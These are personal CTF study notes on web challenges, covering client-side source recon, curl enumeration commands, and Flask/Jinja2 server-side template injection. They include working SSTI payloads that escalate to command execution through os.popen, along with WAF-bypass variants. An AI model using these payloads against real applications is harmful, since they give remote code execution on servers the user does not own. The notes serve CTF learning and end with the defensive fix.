# Web Notes

## Triage playbook (easy, ≤1 page)

Fill from drills — each new line must cite the drill that taught it.

- Read HTML, JavaScript, and network requests before guessing.
- Look for client-side secrets, hidden routes, cookies, and weak validation.
- Reproduce requests with a script when manual browser steps become repetitive.

## Client-Side Recon: Read What You Were Already Given

**Everything the browser renders was sent to the browser.** Markup,
styles, scripts and inline config are delivered as source to anyone who
asks. Reading them is not an exploit — it is reading what you were handed.
Minification and obfuscation raise effort, never permission.

### A Page Is Not One File

Loading one URL triggers several requests, and each has its own comment
syntax to check:

| File | Pulled in by | Comments |
| --- | --- | --- |
| the HTML | the address bar | `<!-- ... -->` |
| stylesheets | `<link rel="stylesheet" href>` | `/* ... */` |
| scripts | `<script src>` | `/* ... */` and `//` |
| sourcemaps | `//# sourceMappingURL=…` | hands over *pre-minified* source |

Enumerate the assets; do not stop at the page. Sourcemaps are the biggest
win — a `.map` file often restores original variable names and comments
that minification was assumed to have destroyed.

### view-source vs Elements — Not The Same Thing

| Tool | Shows | Use when |
| --- | --- | --- |
| `view-source:` / `curl` | the **bytes the server sent** | you want ground truth, unmodified by scripts |
| DevTools **Elements** | the **live DOM**, after JS ran | you want the page as it is now |
| DevTools **Sources** / Network | every file fetched | you want the linked CSS/JS |

These disagree on any JS-driven site: a framework builds markup at
runtime, so Elements shows nodes absent from view-source, while a served
HTML comment can be stripped from the DOM. When a challenge says
"inspect", work out which one it means.

Seen in [Insp3ct0r](../practice/cylabacademy/challenges/beginners-guide-to-the-challenge-library/insp3ct0r/README.md),
which splits a flag across HTML, CSS and JS to force checking all three.

### Cheap First Checks On Any Web Target

```bash
curl -s  URL | grep -iE 'flag|todo|secret|key|admin'
curl -sI URL                      # headers: server, cookies, redirects
curl -s  URL/robots.txt           # paths the author wanted hidden
curl -s  URL/sitemap.xml
curl -s  URL/.git/HEAD            # exposed repo -> full source history
```

`solve.py` in the Insp3ct0r folder automates the harvest: fetch a page,
resolve every `<script src>`/`<link href>`, fetch those, and extract each
file's comments by type. Reusable against any target.

### Why This Matters Outside CTFs

Same mechanism, no friendly labelling: API keys hardcoded into frontend
bundles, `//` TODO comments naming internal hostnames, admin endpoints
commented out of the UI but still routed and still live. A secret that
reaches the client is not a secret — it is published.

## Server-Side Template Injection (SSTI)

User input placed into a *template* instead of passed as template *data*. The
engine evaluates it server-side — in Flask/Jinja2 that is Python, so SSTI is RCE.

Seen in [SSTI1](../practice/cylabacademy/challenges/challenge-library/ssti1/README.md),
a Flask app that echoes `content` into an `<h1>`.

### Fingerprint first

Server header → framework → engine (`Werkzeug/Python` → Flask → Jinja2). When the
header hides it, the math probes decide:

| Send | Renders | Engine |
| --- | --- | --- |
| `${7*7}` | `49` | Freemarker / Velocity (Java) |
| `{{7*7}}` | `49` | Jinja2 or Twig |
| `{{7*'7'}}` | `7777777` | Jinja2 (Python) |
| `{{7*'7'}}` | `49` | Twig (PHP) |

The tell that it's SSTI and not just reflection: `ls` echoes as literal `ls`, but
`{{ls}}` renders empty (undefined variable → evaluated).

### The escalation ladder

Each rung is one request:

1. Confirm evaluation — `{{ 7*7 }}` → `49`
2. Reach Python — `{{ ''.__class__ }}` → `<class 'str'>`
3. Reach `os` — `{{ lipsum.__globals__['os'] }}`
4. Run a command — `{{ lipsum.__globals__['os'].popen('ls').read() }}`
5. Read the flag — `{{ lipsum.__globals__['os'].popen('cat flag').read() }}`

### Which form, and when

Only a **function** has `__globals__` — that one rule picks the shape. `os` in the
module's globals → `['os']`; if not, import it via `__builtins__`.

| Form | Reach for it when |
| --- | --- |
| `lipsum.__globals__['os']` | **First, always.** Plain Flask/Jinja2, nothing filtered (this was SSTI1). `lipsum` is a function, so no `.__init__` hop. |
| `cycler.__init__.__globals__['os']` | The word `lipsum` is blocked/out of scope. `cycler`/`joiner`/`namespace` are classes → step through `.__init__` to reach a function. |
| `…__globals__['__builtins__']['__import__']('os')` | `['os']` throws KeyError — that module never imported `os`. Universal fallback. |
| `''.__class__.__mro__[-1].__subclasses__()` | No callable in scope (sandboxed env / stripped globals); you only control a bare value. No function = no `__globals__`, so climb the class tree. Last resort. |
| `lipsum\|attr('__globals__')`, `['o'+'s']`, `request.args.x` | A WAF blocks the *words* (`__class__`, `os`). Same route, hidden: `\|attr()` for the dot, split strings, or pull the word from the request. |

One sentence: *in a Jinja2 sandbox, reach `os` by stealing the `__globals__` off any
function in scope.*

### Why This Matters Outside CTFs

SSTI is remote code execution and sits in the OWASP injection family. It appears
wherever an app builds a template from untrusted input: a "custom email signature",
a name rendered into a receipt, a user-defined report. Fix: never build a template
from user input — pass the input as a variable the fixed template reads.

## Repo Examples

- [CyLab SSTI1](../practice/cylabacademy/challenges/challenge-library/ssti1/README.md) — Flask/Jinja2 SSTI to RCE via `lipsum.__globals__`
- [CyLab Insp3ct0r](../practice/cylabacademy/challenges/beginners-guide-to-the-challenge-library/insp3ct0r/README.md) — client-side source, comments across HTML/CSS/JS
- [LA CTF lucky-flag](../events/2025/la-ctf/web/lucky-flag/README.md)
- [LA CTF mavs-fan](../events/2025/la-ctf/web/mavs-fan/README.md)
